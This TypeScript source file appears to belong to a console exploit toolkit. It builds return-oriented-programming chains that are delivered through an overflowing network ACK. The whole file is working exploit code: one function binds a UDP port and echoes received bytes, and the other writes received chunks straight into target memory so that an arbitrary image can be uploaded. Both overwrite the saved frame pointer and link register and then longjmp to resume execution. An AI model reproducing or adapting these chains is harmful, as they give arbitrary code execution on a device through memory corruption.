/**
 * Recv-gate ACKs: self-contained ACKs that bind a UDP port and `Recv` bytes
 * straight off the wire into console memory, instead of carrying them in the
 * ACK's own spill (`bootstrap.ts`'s `buildPoke`). Two shapes: a one-shot
 * bind/wait/nonblocking-recv/echo probe, and the Recv-uploader that replaced
 * the resident image's twelve pokes with three 960-byte chunks.
 */

import {
  MAIN_G_BLR_X8,
  MAIN_G_BR_X6,
  MAIN_G_ENTRY,
  MAIN_G_LDP_X0_X1,
  MAIN_G_LDR_X0_W1_SP,
  MAIN_G_LDR_X0_X19_38,
  MAIN_G_LDR_X8_SP8,
  MAIN_G_LDR_X8_X0_30,
  MAIN_G_SET_X0,
  MAIN_G_SIDEEFFECT_X8,
  MAIN_G_STORE_X0_X19,
  MAIN_G_STORE_X1_X19,
  MAIN_G_STP_X0_X1,
  MAIN_G_SUB_X8_X19,
  MAIN_G_ADD_X1_SP12,
  MAIN_G_ZERO_X4_X5,
  MAIN_LONGJMP_PLT,
  MAIN_RESUME_VA,
  MAIN_SOCKET_PLT,
  SDK_BIND_VA,
  SDK_CLOSE_VA,
  SDK_MULTIPOP_VA,
  SDK_RECV_VA,
  SDK_SENDTO_VA,
  SDK_SLEEP_VA,
} from '../violet/index.ts';
import { Base, Chain } from '../rop/index.ts';
import { ackBuilderKwargs, buildAckBody, pokeU64, MAX_CHAIN_WORDS, type AckBuilderKwargs } from './overflow.ts';
import { SCRATCH_OFF, declareScratchArena, sockaddrIn } from './bootstrap.ts';

function neg64(v: bigint): bigint {
  return (-v) & ((1n << 64n) - 1n);
}

/** FreeBSD-derived `nn::socket::MsgFlag`: `0x80` is `MSG_DONTWAIT` (the SDK
 * `detail::Recv` body forwards the flags word unchanged). */
export const MSG_DONTWAIT = 0x80;

export const RECV_RX_BUF_OFF = 0x90; // FD_SLOT_OFF(0x80) + 0x10
export const RECV_PC_SA_OFF = RECV_RX_BUF_OFF + 8; // 0x98
export const RECV_MARKER = new Uint8Array([...new TextEncoder().encode('NORX'), 0, 0, 0, 0]);
export const RECV_LEN_DEFAULT = 4;
export const RECV_BIND_PORT_DEFAULT = 31400;
/** Bounded wait before the nonblocking Recv: the socket is already bound, so
 * a spray sent during this window lands in its receive buffer; Recv
 * (MSG_DONTWAIT) then returns the queued datagram or EAGAIN (NORX), never
 * blocking if the link is quiet. */
export const RECV_WAIT_NS_DEFAULT = 50_000_000;

/** Bounded bind/Recv window for the Recv-uploader: the host
 * sprays the chunk at the bound port while this ACK is in flight. */
export const UPLOAD_WAIT_NS_DEFAULT = 150_000_000;
export const UPLOAD_RECV_LEN_MAX = 1472; // single unfragmented UDP payload

export interface BuildRecvGateOptions {
  readonly bindPort?: number;
  readonly recvLen?: number;
  readonly waitNs?: number;
  readonly scratch?: bigint;
}

/**
 * Builds ONE self-contained ACK that binds a UDP port, waits boundedly,
 * receives nonblocking, echoes the datagram (or `NORX` on timeout), and
 * resumes (104 words == `MAX_CHAIN_WORDS`, exactly).
 */
export function buildRecvGate(
  mainBase: bigint,
  sdkBase: bigint,
  pcIp: string,
  replyPort: number,
  options: BuildRecvGateOptions = {},
): AckBuilderKwargs {
  const bindPort = options.bindPort ?? RECV_BIND_PORT_DEFAULT;
  const recvLen = options.recvLen ?? RECV_LEN_DEFAULT;
  const waitNs = options.waitNs ?? RECV_WAIT_NS_DEFAULT;
  const scratch = options.scratch ?? BigInt(SCRATCH_OFF);
  if (recvLen < 1 || recvLen > 8) throw new RangeError(`recvLen must be 1..8, got ${recvLen}`);
  if (waitNs < 0 || waitNs > 1_000_000_000) throw new RangeError(`waitNs must be 0..1e9, got ${waitNs}`);

  const main = new Base('main', mainBase);
  const { layout: lay } = declareScratchArena(mainBase, scratch);
  const rxBuf = lay.scratch + BigInt(RECV_RX_BUF_OFF);
  const pcSa = lay.scratch + BigInt(RECV_PC_SA_OFF);
  const fdMinus = lay.fdSlot - 0x38n;

  const bindSa = sockaddrIn('0.0.0.0', bindPort);
  const pcSaBytes = sockaddrIn(pcIp, replyPort);
  const bindQ = new DataView(bindSa.buffer).getBigUint64(0, true);
  const pcQ = new DataView(pcSaBytes.buffer).getBigUint64(0, true);
  const markerQ = new DataView(RECV_MARKER.buffer).getBigUint64(0, true);
  const multipop = sdkBase + BigInt(SDK_MULTIPOP_VA);
  const bindAddr = sdkBase + BigInt(SDK_BIND_VA);
  const recvAddr = sdkBase + BigInt(SDK_RECV_VA);
  const sendtoAddr = sdkBase + BigInt(SDK_SENDTO_VA);
  const sleepAddr = sdkBase + BigInt(SDK_SLEEP_VA);

  const chain = new Chain();
  // --- 1. Entry + F-capture + Jret staging (22 words) ---------------------
  chain.emit([main.at(MAIN_G_ZERO_X4_X5), 0n], ['recv sp_to_x1 next (0xc063ec; x1=F+0xc)', "recv skipped word1 (clobbered, don't-care)"]);
  chain.emit([0n, main.at(MAIN_G_STORE_X1_X19)], ['recv 0xc063ec x29=word2 (junk)', 'recv 0xc063ec next=word3 (0x3c04b4)']);
  chain.emit([main.at(MAIN_G_SET_X0), 0xcn], ['recv 0x3c04b4 next (0x6ca910)', 'recv new x19=0xc']);
  chain.emit([main.at(MAIN_G_LDR_X8_X0_30), lay.jret + 0x68n - 0x30n], ['recv 0x6ca910 next (0x2b4104)', 'recv x0=&Jret+0x38']);
  chain.emit([main.at(MAIN_G_SUB_X8_X19), 0n], ['recv 0x2b4104 next (0x2d6e4)', 'recv spare']);
  chain.emit([0n, main.at(MAIN_G_SUB_X8_X19), lay.jret + 0x00n - 0x18n, neg64(0x640n)], [
    'recv sub1 x29', 'recv sub1 next (0x2d6e4)', 'recv sub1 new x20=Jret+0x00-0x18', 'recv sub1 new x19=-0x640',
  ]);
  chain.emit([0n, main.at(MAIN_G_SET_X0), 0n, lay.jret + 0x58n], [
    'recv sub2 x29', 'recv sub2 next (0x6ca910)', 'recv sub2 new x20=0', 'recv sub2 new x19=Jret+0x58',
  ]);
  chain.emit([main.at(MAIN_G_STORE_X0_X19), main.at(MAIN_RESUME_VA)], ['recv Jret+0x58 next (0x1751f0)', 'recv x0=RESUME_VA']);
  chain.emit([main.at(MAIN_G_SET_X0), rxBuf], ['recv Jret+0x58 next (0x6ca910; stage bind sockaddr)', 'recv Jret+0x58 new x19=rx_buf']);
  chain.assertWordCount(22);

  // --- 2. Stage Bind sockaddr qword at rx_buf (4 words) -------------------
  chain.emit([main.at(MAIN_G_STORE_X0_X19), bindQ], ['recv bind_q store next (0x1751f0)', 'recv x0=bind sockaddr qword']);
  chain.emit([main.at(MAIN_G_ENTRY), 0n], ['recv bind_q store next (0x396c40; Socket)', 'recv bind_q new x19=0']);
  chain.assertWordCount(26);

  // --- 3. Socket(AF_INET=2, SOCK_DGRAM=2, 0), save fd at fd_slot ---------
  chain.emit([main.at(MAIN_G_LDR_X0_W1_SP), 0n, 0n, lay.fdSlot], ['recv socket 0x396c40 next (0xe0e14)', 'recv socket x2=0', 'recv socket x20=0', 'recv socket x19=fd_slot']);
  chain.emit([2n, 2n, 0n, main.at(MAIN_G_SIDEEFFECT_X8)], ['recv socket x0=2 (AF_INET)', 'recv socket w1=2 (SOCK_DGRAM)', 'recv socket x29', 'recv socket next (0x1f5804)']);
  chain.emit([main.at(MAIN_G_BLR_X8), main.at(MAIN_SOCKET_PLT)], ['recv socket 0x1f5804 next (0x147450)', 'recv socket x8=Socket stub']);
  chain.emit([main.at(MAIN_G_STORE_X0_X19), 0n], ['recv socket 0x147450 next (0x1751f0)', 'recv socket spare']);
  chain.emit([multipop, fdMinus], ['recv socket 0x1751f0 next (sdk multi-pop; Bind)', 'recv socket new x19=fd_slot-0x38']);
  chain.assertWordCount(40);

  // --- 4. Bind(fd, &rx_buf, 16): multi-pop + 0x25348c fd load + br x6 -----
  chain.emit([0n, rxBuf, 16n, 0n, 0n, 0n, bindAddr, 0n, 0n, main.at(MAIN_G_LDR_X0_X19_38)], [
    'recv bind x0 (fd loaded next)', 'recv bind x1=&rx_buf', 'recv bind x2=16', 'recv bind x3=0', 'recv bind x4=0',
    'recv bind x5=0', 'recv bind x6=sdk Bind body', 'recv bind x7=0', 'recv bind x29=0', 'recv bind next (0x25348c)',
  ]);
  chain.emit([main.at(MAIN_G_BR_X6), fdMinus], ['recv bind 0x25348c next (br x6)', 'recv bind new x19=fd_minus']);
  chain.emit([main.at(MAIN_G_LDP_X0_X1), fdMinus], ['recv bind br-x6 return next (0x28e458; block2)', 'recv bind br-x6 new x19=fd_minus']);
  chain.assertWordCount(54);

  // --- 5. Stage [NORX marker, pc_sa] at rx_buf (6 words) ------------------
  chain.emit([markerQ, pcQ, main.at(MAIN_G_STP_X0_X1), rxBuf], ['recv marker qword', 'recv pc sockaddr qword', 'recv block2 next (0x235e60)', 'recv block2 store at rx_buf']);
  chain.emit([main.at(MAIN_G_LDP_X0_X1), fdMinus], ['recv block2 next (0x28e458; sleep)', 'recv block2 new x19=fd_minus']);
  chain.assertWordCount(60);

  // --- 6. Bounded wait: SleepThread(waitNs) -------------------------------
  chain.emit([BigInt(waitNs), 0n, main.at(MAIN_G_SIDEEFFECT_X8), fdMinus], ['recv sleep x0=wait_ns', 'recv sleep x1=0', 'recv sleep next (0x1f5804)', 'recv sleep x19=fd_minus']);
  chain.emit([main.at(MAIN_G_BLR_X8), sleepAddr], ['recv sleep 0x1f5804 next (0x147450)', 'recv sleep x8=sdk SleepThread body']);
  chain.emit([multipop, 0n], ['recv sleep 0x147450 next (sdk multi-pop; Recv)', 'recv sleep spare']);
  chain.assertWordCount(68);

  // --- 7. Recv(fd, rx_buf, recvLen, MSG_DONTWAIT) -------------------------
  chain.emit([0n, rxBuf, BigInt(recvLen), BigInt(MSG_DONTWAIT), 0n, 0n, recvAddr, 0n, 0n, main.at(MAIN_G_LDR_X0_X19_38)], [
    'recv recv x0 (fd loaded next)', 'recv recv x1=&rx_buf', 'recv recv x2=recv_len', 'recv recv x3=MSG_DONTWAIT',
    'recv recv x4=0', 'recv recv x5=0', 'recv recv x6=sdk Recv body', 'recv recv x7=0', 'recv recv x29=0', 'recv recv next (0x25348c)',
  ]);
  chain.emit([main.at(MAIN_G_BR_X6), fdMinus], ['recv recv 0x25348c next (br x6)', 'recv recv new x19=fd_minus']);
  chain.emit([multipop, fdMinus], ['recv recv br-x6 return next (sdk multi-pop; SendTo)', 'recv recv br-x6 new x19=fd_minus']);
  chain.assertWordCount(82);

  // --- 8. SendTo(fd, rx_buf, recvLen, 0, &pc_sa, 16) ----------------------
  chain.emit([0n, rxBuf, BigInt(recvLen), 0n, pcSa, 16n, sendtoAddr, 0n, 0n, main.at(MAIN_G_LDR_X0_X19_38)], [
    'recv sendto x0 (fd loaded next)', 'recv sendto x1=&rx_buf', 'recv sendto x2=recv_len', 'recv sendto x3=0',
    'recv sendto x4=&pc_sa', 'recv sendto x5=16', 'recv sendto x6=sdk SendTo body', 'recv sendto x7=0',
    'recv sendto x29=0', 'recv sendto next (0x25348c)',
  ]);
  chain.emit([main.at(MAIN_G_BR_X6), fdMinus], ['recv sendto 0x25348c next (br x6)', 'recv sendto new x19=fd_minus']);
  chain.emit([main.at(MAIN_G_LDP_X0_X1), 0n], ['recv sendto br-x6 return next (0x28e458; return)', 'recv sendto br-x6 new x19=0']);
  chain.assertWordCount(96);

  // --- 9. longjmp(Jret, 1): VERBATIM from the loader/oneshot tail ---------
  chain.emit([lay.jret, 1n, main.at(MAIN_G_SIDEEFFECT_X8), 0n], ['recv return x0=Jret', 'recv return x1=1', 'recv return next (0x1f5804)', 'recv return x19']);
  chain.emit([main.at(MAIN_G_BLR_X8), main.at(MAIN_LONGJMP_PLT)], ['recv return 0x1f5804 next (0x147450)', 'recv return x8=longjmp PLT']);
  chain.emit([0n, 0n], ['recv return 0x147450 next (never returns)', 'recv return spare']);
  chain.assertWordCount(104);
  chain.assertMaxWords(MAX_CHAIN_WORDS);

  const body = buildAckBody({ chainWords: chain.words, savedFp: 0x4343434343434343n, savedLr: main.at(MAIN_G_ADD_X1_SP12) });
  pokeU64(body, 0x23c, lay.jret + 0x68n);
  pokeU64(body, 0x234, lay.jret + 0x68n - 0x18n);
  return ackBuilderKwargs(body);
}

export interface BuildUploadRecvGateOptions {
  readonly waitNs?: number;
  readonly scratch?: bigint;
}

/**
 * Builds ONE self-contained ACK that binds `bindPort`, sleeps a bounded
 * window, nonblocking-`Recv`'s one datagram straight into `destAddr`, closes
 * the socket, and longjmp-resumes (100 words <= 104).
 *
 * Used by the serve-hold bootstrap to upload the resident image in 3 ACKs
 * (960 B each) instead of pokes. The host sprays the chunk at
 * `console:bindPort` while this ACK is in flight. There is no UDP reply: the
 * pre-spawn image CRC (the bootstrap sequence's `check_image_crc` step)
 * catches any chunk lost or corrupted.
 */
export function buildUploadRecvGate(
  mainBase: bigint,
  sdkBase: bigint,
  options: { readonly bindPort: number; readonly destAddr: bigint; readonly recvLen: number } & BuildUploadRecvGateOptions,
): AckBuilderKwargs {
  const { bindPort, destAddr, recvLen } = options;
  const waitNs = options.waitNs ?? UPLOAD_WAIT_NS_DEFAULT;
  const scratch = options.scratch ?? BigInt(SCRATCH_OFF);
  if (destAddr <= 0n) throw new RangeError(`destAddr must be a positive address, got ${destAddr}`);
  if (recvLen < 1 || recvLen > UPLOAD_RECV_LEN_MAX) throw new RangeError(`recvLen must be 1..${UPLOAD_RECV_LEN_MAX}, got ${recvLen}`);
  if (waitNs < 0 || waitNs > 1_000_000_000) throw new RangeError(`waitNs must be 0..1e9, got ${waitNs}`);

  const main = new Base('main', mainBase);
  const { layout: lay } = declareScratchArena(mainBase, scratch);
  const fdMinus = lay.fdSlot - 0x38n;
  const bindSaBytes = sockaddrIn('0.0.0.0', bindPort);
  const bindQ0 = new DataView(bindSaBytes.buffer).getBigUint64(0, true);
  const bindQ1 = new DataView(bindSaBytes.buffer).getBigUint64(8, true);
  const multipop = sdkBase + BigInt(SDK_MULTIPOP_VA);
  const bindAddr = sdkBase + BigInt(SDK_BIND_VA);
  const recvAddr = sdkBase + BigInt(SDK_RECV_VA);
  const sleepAddr = sdkBase + BigInt(SDK_SLEEP_VA);
  const closeAddr = sdkBase + BigInt(SDK_CLOSE_VA);

  const chain = new Chain();
  // --- 1. Entry + F-capture + Jret staging (20 words, keepalive verbatim) --
  chain.emit([main.at(MAIN_G_ZERO_X4_X5), 0n], ['upload sp_to_x1 next (0xc063ec; x1=F+0xc)', "upload skipped word1 (clobbered, don't-care)"]);
  chain.emit([0n, main.at(MAIN_G_STORE_X1_X19)], ['upload 0xc063ec x29=word2 (junk)', 'upload 0xc063ec next=word3 (0x3c04b4)']);
  chain.emit([main.at(MAIN_G_SET_X0), 0xcn], ['upload 0x3c04b4 next (0x6ca910)', 'upload new x19=0xc']);
  chain.emit([main.at(MAIN_G_LDR_X8_X0_30), lay.jret + 0x68n - 0x30n], ['upload 0x6ca910 next (0x2b4104)', 'upload x0=&Jret+0x38']);
  chain.emit([main.at(MAIN_G_SUB_X8_X19), 0n], ['upload 0x2b4104 next (0x2d6e4)', 'upload spare']);
  chain.emit([0n, main.at(MAIN_G_SUB_X8_X19), lay.jret + 0x00n - 0x18n, neg64(0x640n)], [
    'upload sub1 x29', 'upload sub1 next (0x2d6e4)', 'upload sub1 new x20=Jret+0x00-0x18', 'upload sub1 new x19=-0x640',
  ]);
  chain.emit([0n, main.at(MAIN_G_SET_X0), 0n, lay.jret + 0x58n], [
    'upload sub2 x29', 'upload sub2 next (0x6ca910)', 'upload sub2 new x20=0', 'upload sub2 new x19=Jret+0x58',
  ]);
  chain.emit([main.at(MAIN_G_STORE_X0_X19), main.at(MAIN_RESUME_VA)], ['upload Jret+0x58 next (0x1751f0)', 'upload x0=RESUME_VA']);
  chain.assertWordCount(20);

  // --- 2. Stage 16-byte Bind sockaddr at lay.sockaddr ----------------------
  chain.emit([main.at(MAIN_G_LDP_X0_X1), 0n], ['upload Jret+0x58 next (0x28e458; stage bind_sa)', 'upload Jret+0x58 new x19=0']);
  chain.emit([bindQ0, bindQ1, main.at(MAIN_G_STP_X0_X1), lay.sockaddr], ['upload bind_sa q0', 'upload bind_sa q1', 'upload bind_sa store next (0x235e60)', 'upload bind_sa store addr']);
  chain.emit([main.at(MAIN_G_ENTRY), 0n], ['upload bind_sa stp next (0x396c40; Socket)', 'upload bind_sa stp new x19=0']);
  chain.assertWordCount(28);

  // --- 3. Socket(AF_INET=2, SOCK_DGRAM=2, 0), save fd at fd_slot ----------
  chain.emit([main.at(MAIN_G_LDR_X0_W1_SP), 0n, 0n, lay.fdSlot], ['upload socket 0x396c40 next (0xe0e14; x2=0)', 'upload socket x2=0', 'upload socket x20=0', 'upload socket x19=fd_slot']);
  chain.emit([2n, 2n, 0n, main.at(MAIN_G_SIDEEFFECT_X8)], ['upload socket x0=2 (AF_INET)', 'upload socket w1=2 (SOCK_DGRAM)', 'upload socket x29', 'upload socket next (0x1f5804)']);
  chain.emit([main.at(MAIN_G_BLR_X8), main.at(MAIN_SOCKET_PLT)], ['upload socket 0x1f5804 next (0x147450)', 'upload socket x8=Socket stub']);
  chain.emit([main.at(MAIN_G_STORE_X0_X19), 0n], ['upload socket 0x147450 next (0x1751f0; store fd)', 'upload socket spare']);
  chain.emit([multipop, fdMinus], ['upload socket store fd next (sdk multipop; Bind)', 'upload socket store fd new x19=fd_minus']);
  chain.assertWordCount(42);

  // --- 4. Bind(fd, &bind_sa, 16): multipop + 0x25348c + br x6 -------------
  chain.emit([0n, lay.sockaddr, 16n, 0n, 0n, 0n, bindAddr, 0n, 0n, main.at(MAIN_G_LDR_X0_X19_38)], [
    'upload bind x0 (fd loaded next)', 'upload bind x1=&bind_sa', 'upload bind x2=16', 'upload bind x3=0',
    'upload bind x4=0', 'upload bind x5=0', 'upload bind x6=sdk Bind body', 'upload bind x7=0',
    'upload bind x29=0', 'upload bind next (0x25348c)',
  ]);
  chain.emit([main.at(MAIN_G_BR_X6), fdMinus], ['upload bind 0x25348c next (br x6)', 'upload bind new x19=fd_minus']);
  chain.emit([main.at(MAIN_G_LDP_X0_X1), fdMinus], ['upload bind br-x6 return next (0x28e458; SleepThread)', 'upload bind br-x6 new x19=fd_minus']);
  chain.assertWordCount(56);

  // --- 5. SleepThread(waitNs): bounded window while host sprays chunk -----
  chain.emit([BigInt(waitNs), 0n, main.at(MAIN_G_SIDEEFFECT_X8), fdMinus], ['upload sleep x0=wait_ns', 'upload sleep x1=0', 'upload sleep next (0x1f5804)', 'upload sleep x19=fd_minus']);
  chain.emit([main.at(MAIN_G_BLR_X8), sleepAddr], ['upload sleep 0x1f5804 next (0x147450)', 'upload sleep x8=sdk SleepThread body']);
  chain.emit([multipop, 0n], ['upload sleep 0x147450 next (sdk multipop; Recv)', 'upload sleep spare']);
  chain.assertWordCount(64);

  // --- 6. Recv(fd, destAddr, recvLen, MSG_DONTWAIT) -----------------------
  chain.emit([0n, destAddr, BigInt(recvLen), BigInt(MSG_DONTWAIT), 0n, 0n, recvAddr, 0n, 0n, main.at(MAIN_G_LDR_X0_X19_38)], [
    'upload recv x0 (fd loaded next)', 'upload recv x1=&dest_addr', 'upload recv x2=recv_len', 'upload recv x3=MSG_DONTWAIT',
    'upload recv x4=0', 'upload recv x5=0', 'upload recv x6=sdk Recv body', 'upload recv x7=0', 'upload recv x29=0',
    'upload recv next (0x25348c)',
  ]);
  chain.emit([main.at(MAIN_G_BR_X6), fdMinus], ['upload recv 0x25348c next (br x6)', 'upload recv new x19=fd_minus']);
  chain.emit([multipop, fdMinus], ['upload recv br-x6 return next (sdk multipop; Close)', 'upload recv br-x6 new x19=fd_minus']);
  chain.assertWordCount(78);

  // --- 7. Close(fd) via sdk+SDK_CLOSE_VA body -----------------------------
  chain.emit([0n, 0n, 0n, 0n, 0n, 0n, closeAddr, 0n, 0n, main.at(MAIN_G_LDR_X0_X19_38)], [
    'upload close x0 (fd loaded next)', 'upload close x1=0', 'upload close x2=0', 'upload close x3=0', 'upload close x4=0',
    'upload close x5=0', 'upload close x6=sdk Close body', 'upload close x7=0', 'upload close x29=0',
    'upload close next (0x25348c)',
  ]);
  chain.emit([main.at(MAIN_G_BR_X6), fdMinus], ['upload close 0x25348c next (br x6)', 'upload close new x19=fd_minus']);
  chain.emit([main.at(MAIN_G_LDP_X0_X1), 0n], ['upload close br-x6 return next (0x28e458; longjmp)', 'upload close br-x6 new x19=0']);
  chain.assertWordCount(92);

  // --- 8. longjmp(Jret, 1): keepalive tail verbatim -----------------------
  chain.emit([lay.jret, 1n, main.at(MAIN_G_SIDEEFFECT_X8), 0n], ['upload return x0=Jret', 'upload return x1=1', 'upload return next (0x1f5804)', 'upload return x19=0']);
  chain.emit([main.at(MAIN_G_BLR_X8), main.at(MAIN_LONGJMP_PLT)], ['upload return 0x1f5804 next (0x147450)', 'upload return x8=longjmp PLT']);
  chain.emit([0n, 0n], ['upload return 0x147450 next (never returns)', 'upload return spare']);
  chain.assertWordCount(100);
  chain.assertMaxWords(MAX_CHAIN_WORDS);

  const body = buildAckBody({ chainWords: chain.words, savedFp: 0x4343434343434343n, savedLr: main.at(MAIN_G_ADD_X1_SP12) });
  pokeU64(body, 0x23c, lay.jret + 0x68n);
  pokeU64(body, 0x234, lay.jret + 0x68n - 0x18n);
  return ackBuilderKwargs(body);
}
